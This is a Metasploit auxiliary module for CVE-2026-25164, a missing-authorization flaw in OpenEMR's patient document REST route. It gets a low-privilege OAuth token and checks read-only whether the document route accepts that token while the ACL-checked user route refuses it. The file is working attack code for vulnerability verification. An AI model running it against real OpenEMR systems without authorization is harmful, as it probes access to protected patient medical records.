##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Document REST Route Missing Authorization',
        'Description' => %q{
          Missing function-level authorization (CWE-862) in the OpenEMR REST API prior to 8.0.0.
          apis/routes/_rest_routes_standard.inc.php does not call
          RestConfig::request_authorization_check() for the patient document routes (other patient
          routes do). Any valid OAuth token can reach the document controller for any patient,
          regardless of the token's OpenEMR ACLs. This module confirms the flaw read-only and
          differentially: with a low-priv bearer, GET /api/patient/1/document reaches the
          controller (not a 401/403 authz denial) while the ACL-checked /api/user route returns
          401/403 for the same token.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-25164']],
        'DisclosureDate' => '2026-03-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('APIBASE', [true, 'REST API base path', '/apis/default']),
        OptString.new('PID', [true, 'Patient id whose documents to probe', '1']),
        OptString.new('USERNAME', [true, 'OpenEMR username (low-priv)', 'lowpriv']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('OAUTHHOST', [true, 'Host used for the OAuth flow (must match site_addr_oath)', 'localhost']),
        OptString.new('PYTHON', [true, 'Python interpreter with playwright', '/home/rezwan/openemr-lab/.amender-bvenv/bin/python']),
        OptString.new('HELPER', [true, 'Path to oauth_login.py bearer helper', '/home/rezwan/openemr-lab/src/oauth_login.py']),
        OptString.new('BEARER', [false, 'Optional pre-minted OAuth token (skips the helper)', ''])
      ]
    )
  end

  SCOPE = 'openid offline_access api:oemr user/document.read user/document.write user/patient.read user/user.read'.freeze

  def mint_bearer(scope)
    return datastore['BEARER'] unless datastore['BEARER'].to_s.empty?

    require 'open3'
    target = "http://#{datastore['OAUTHHOST']}:#{datastore['RPORT']}"
    cmd = [datastore['PYTHON'], datastore['HELPER'], '--target', target,
           '--user', datastore['USERNAME'], '--password', datastore['PASSWORD'],
           '--scope', scope, '--emit-token']
    print_status("Minting OAuth bearer as '#{datastore['USERNAME']}' via oauth_login.py...")
    begin
      token, err, status = ::Open3.capture3(*cmd)
    rescue StandardError => e
      print_error("Could not run OAuth helper: #{e.message}")
      return nil
    end
    unless status.success?
      print_error("OAuth helper failed (exit #{status.exitstatus}): #{err.to_s.strip[0, 300]}")
      return nil
    end
    token = token.to_s.strip
    if token.empty?
      print_error('OAuth helper returned an empty token')
      return nil
    end
    print_good("Bearer minted (#{token.length} chars)")
    token
  end

  def api_get(path, vars = {})
    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], datastore['APIBASE'], path),
      'headers' => { 'Authorization' => "Bearer #{@bearer}" },
      'vars_get' => vars
    )
  end

  def run
    @bearer = mint_bearer(SCOPE)
    return if @bearer.nil?

    doc = api_get("api/patient/#{datastore['PID']}/document", { 'path' => '' })
    usr = api_get('api/user')
    if doc.nil? || usr.nil?
      print_error('No response from REST API')
      return
    end

    doc_reached = ![401, 403].include?(doc.code)
    usr_denied = [401, 403].include?(usr.code)

    print_status("GET /api/patient/#{datastore['PID']}/document -> #{doc.code} (reached_controller=#{doc_reached})")
    print_status("GET /api/user -> #{usr.code} (acl_denied=#{usr_denied})")

    if doc_reached && usr_denied
      print_good('CVE-2026-25164 confirmed - document route processed a non-authorized token ' \
                 '(no request_authorization_check) while the ACL-checked /api/user denied the ' \
                 'same token. Missing function-level authorization (CWE-862).')
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'document REST route missing authorization (differential)')
    else
      print_error('Not confirmed (document route also denied, or /api/user not ACL-gated for this token)')
    end
  end
end
